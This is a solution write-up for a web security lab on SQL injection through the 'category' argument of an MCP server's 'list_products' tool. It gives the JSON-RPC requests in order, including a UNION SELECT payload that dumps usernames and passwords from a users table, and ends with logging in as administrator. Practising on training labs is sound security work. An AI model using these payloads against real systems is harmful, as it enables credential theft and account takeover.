# Lab 03 — SQL injection in an MCP server tool

> **—** · [Official lab](https://portswigger.net/web-security/mcp/lab-sql-injection-in-an-mcp-tool)

**Entry point:** `list_products` tool's `category` argument · **Technique:** UNION attack

## Goal

Use the MCP server to retrieve the administrator's password, then log in as
the `administrator` user.

## Solution

1. In Burp's browser, visit the lab — the website doesn't let you filter
   products by category (the MCP server does).
2. Send an `initialize` request to `/mcp`:

```
POST /mcp HTTP/1.1
Content-Type: application/json
Accept: application/json, text/event-stream

{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"repeater","version":"1.0"}}}
```

3. Change the body to `{"jsonrpc":"2.0","id":2,"method":"tools/list"}` and send
   again. The `list_products` tool takes an optional `category` argument.
4. Call the tool with a category containing a single quote:

```
{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"list_products","arguments":{"category":"'"}}}
```

   The error response shows the argument is placed directly into a SQL query.
5. The tool returns two text columns per product (`name`, `description`), so a
   UNION attack fits. Retrieve usernames and passwords from the `users` table:

```
{"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"list_products","arguments":{"category":"' UNION SELECT username, password FROM users--"}}}
```

6. In the response, find the entry whose name is `administrator` — its
   description is the administrator's password.
7. Click **My account** and log in as `administrator` — lab solved.

## Notes

- Same UNION methodology as the classic SQLi labs, but the injection point is
  a JSON-RPC tool argument instead of a URL parameter — the server-side query
  is identical.
- Error on a lone quote first: a verbose error in a tool response is your
  confirmation that no sanitization happens before the query.
